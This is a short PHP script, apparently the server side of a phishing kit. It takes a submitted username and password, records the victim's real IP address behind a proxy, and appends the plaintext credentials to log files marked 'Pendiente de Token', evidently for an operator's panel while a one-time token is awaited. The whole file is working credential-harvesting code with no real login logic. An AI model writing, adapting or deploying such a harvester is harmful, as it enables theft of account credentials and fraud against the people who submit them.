<?php
session_start();
ini_set('display_errors', 1);
error_reporting(E_ALL);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = isset($_POST['usr']) ? $_POST['usr'] : 'No capturado';
    $clave = isset($_POST['pwd']) ? $_POST['pwd'] : 'No capturado';

    // Capturar la IP real considerando el proxy de Render
    $ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
    if (strpos($ip_cliente, ',') !== false) {
        $ip_parts = explode(',', $ip_cliente);
        $ip_cliente = trim($ip_parts[0]);
    }

    // Guardar en sesión
    $_SESSION['usuario'] = $usuario;
    $_SESSION['clave'] = $clave;
    $_SESSION['ip'] = $ip_cliente;

    // Crear el registro incluyendo la IP real
    $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Estado: Pendiente de Token\n";

    // Escribir en ambas rutas (raíz y /tmp/) para asegurar compatibilidad total con el panel
    $rutas = ["datos.txt", "/tmp/datos.txt"];
    foreach ($rutas as $ruta) {
        // Si el archivo no existe en la raíz, intentamos crearlo de manera segura
        if (!file_exists($ruta)) {
            file_put_contents($ruta, "");
        }
        file_put_contents($ruta, $registro, FILE_APPEND);
    }

    echo "OK";
    exit();
}
?>
